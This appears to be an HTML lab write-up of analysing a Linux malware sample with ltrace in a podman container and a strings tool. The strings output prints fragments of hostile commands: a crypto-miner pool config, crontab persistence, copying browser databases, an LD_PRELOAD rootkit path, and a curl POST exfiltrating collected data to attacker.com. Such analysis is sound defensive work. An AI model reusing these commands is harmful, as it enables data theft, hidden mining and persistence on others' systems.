<html><body>
<h3>Transfering the malware</h3>
<pre> I had to enable ssh on my linux host and then transfer the file to the samples folder.</pre>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/59fd386e-b6e7-48a1-9309-83d9bca9c033" />
<img width="100%"  alt="image" src="https://github.com/user-attachments/assets/c4f2f345-a06a-44cf-a36c-90f08266f71f" />
<br><hr>
<h3>LTrace Command:</h3>
<pre>I first ran "bash linux_malware_analysis_container.sh samples/sample1" which opens up a remote podman instance for dynamic analysis</pre>
<img width="100%" alt="image" src="https://github.com/user-attachments/assets/5593eebf-3005-41e3-ba0a-d7203bb78dea" />
<br>
<pre>I then ran the Ltrace command</pre
<img width="801" height="635" alt="image" src="https://github.com/user-attachments/assets/2b8ee6b0-d75a-4b23-8d77-c3296b461256" />
<br>
<pre>I then copied both the output of the raw ltrace output and the behavioral report to my main device. I opened a terminal with "CNTR + ALT +F3" and ran the following command syntax to copy the files 
~~~ "podman cp [podmanID]:/tmp/ltrace_analysis/[FILENAME].txt [FileName].txt"</pre>
<img width="1425" height="131" alt="image" src="https://github.com/user-attachments/assets/a54402ca-2d0e-477b-830a-6251a5101f76" />
<img width="891" height="148" alt="image" src="https://github.com/user-attachments/assets/f9b73793-4f96-4701-a420-cb0b5d823df3" />
<br><hr><br>
<h3>Browmal Testing:</h3>
<img width="563" height="274" alt="{12226367-F2ED-4EC3-A723-183D8889A119}" src="https://github.com/user-attachments/assets/e042b3aa-8586-4542-b847-b61f7ac98743" />
<img width="1384" height="828" alt="{A050FD66-6FD6-40EA-8AC9-72DE3A315633}" src="https://github.com/user-attachments/assets/dc5134bc-723c-4cd5-8d19-5c8c41ebeac2" />
<pre>MD5:
SHA1:
Sha256:
SSDeep:

File Entopy: 6.2642
Sections: 31
</pre>
<p>Next I analyized the String ouput and the following strings came back as suspicious:</p>
<pre>
This analysis shows strings matching suspicious patterns. 
Active patterns (11 loaded from interesting_patterns.json): 
- URLs - Executables - Registry Keys - Registry Paths - Network Paths - IP Addresses - Email Addresses - Linux Paths - Sensitive Keywords - SQL Commands - Shell Commands 

[+] 7-bit ASCII (s) - Found 15 interesting strings: 
1. /tmp/.xmATUSH 
2. /.bash_h 
3. #!/bin/b 
4. n/bash 
5. _ZZZ\ZZX\ZZ^\ZZ\\ZZR\ZZP\ZZV\ZZT\ZZJ\ZZH\ZZN\ZZL\ZZB\ZZ@\ZZF\ZZD\ZZz\ZZx\ZZ~\ZZ|\ZZr\ZZp\ZZv\ZZt\ZZj\ZZh\ZZn\ZZl\ZZb\ZZ`\ZZf\ZZd\ZZ 
6. ~WZZZZZq[ZZZZZZZZZZZZZZ[ZZZZZZZZZZZZZZZZZZZZZZZ/tmp/.xmrig/mine/tmp/.xmrig/conf{"pool":"[pool.minexmr.com:4444](http://pool.minexmr.com:4444/)","wallet":"attackacker_wallet"} 
7. (crontab -l 2>/dev/null; echo "@reboot /tmp/.xmrig/miner") | cro/tmp/.collected 
8. /tmp/.collected/lected/history_ 
9. /.mozilla/firefo -name "*.sqlite" -exec cp {} /tmp/.collected/browsers/ \; 2>/de/.config/google-/tmp/.rootkit_maLD_PRELOAD rootkit would be installed at /lib/.libprocesshider.sConfiguration: /etc/ld.so.preloa/tmp/.callback.s# Network callbacurl -X POST -d @/tmp/.collected http://attacker.com:8080/exfil il 2>/dev/null 
10. chmod +x /tmp/.cmp/.callback.sh 
11. ev/null; echo "0 * * * * /tmp/.callback.sh") | ch") | crontab - 
12. .shstrtab 
13. .rela.plt 
14. .plt.got 
15. .got.plt 

[+] 8-bit ASCII (S) - Found 15 interesting strings: 
1. H�/tmp/.xmATUSH��� 
2. H�/.bash_h�/ 
3. H�#!/bin/b�# 
4. H�n/bash 
5. _ZZ:_ZZ8_ZZ>_ZZ<_ZZ2_ZZ0_ZZ6_ZZ4_ZZ*_ZZ(_ZZ._ZZ,_ZZ"_ZZ _ZZ&_ZZ$_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZ�_ZZZ\ZZX\ZZ^\ZZ\\ZZR\ZZP\ZZV\ZZT\ZZJ\ZZH\ZZN\ZZL\ZZB\ZZ@\ZZF\ZZD\ZZz\ZZx\ZZ~\ZZ|\ZZr\ZZp\ZZv\ZZt\ZZj\ZZh\ZZn\ZZl\ZZb\ZZ`\ZZf\ZZd\ZZ 
6.ZZZZZ�~WZZZZZjZZZZZZZZZZZZZZZRZZZZZZZZZZZZZZZx[ZZ[ZZZjZZZZZZZZZZZZZZZ�~WZZZZZ}ZZZZZZZZZZZZZZZ[ZZZZZZZ[ZZZZZZZ[ZZZYZZZZZZZZZZZZZZZZZZZ�~WZZZZZq[ZZZZZZZZZZZZZZ[ZZZZZZZZZZZZZZZZZZZZZZZ/tmp/.xmrig/mine/tmp/.xmrig/conf{"pool":"[pool.minexmr.com:4444](http://pool.minexmr.com:4444/)","wallet":"attackacker_wallet"} 
7. (crontab -l 2>/dev/null; echo "@reboot /tmp/.xmrig/miner") | cro/tmp/.collected 
8. /tmp/.collected/lected/history_ 
9. /.mozilla/firefo -name "*.sqlite" -exec cp {} /tmp/.collected/browsers/ \; 2>/de/.config/google-/tmp/.rootkit_maLD_PRELOAD rootkit would be installed at /lib/.libprocesshider.sConfiguration: /etc/ld.so.preloa/tmp/.callback.s# Network callbacurl -X POST -d @/tmp/.collected http://attacker.com:8080/exfil il 2>/dev/null 
10. chmod +x /tmp/.cmp/.callback.sh 
11. ev/null; echo "0 * * * * /tmp/.callback.sh") | ch") | crontab - 
12. .shstrtab 
13. .rela.plt 
14. .plt.got 
15. .got.plt 

[+] Total interesting strings found: 30

</pre>













</body></html>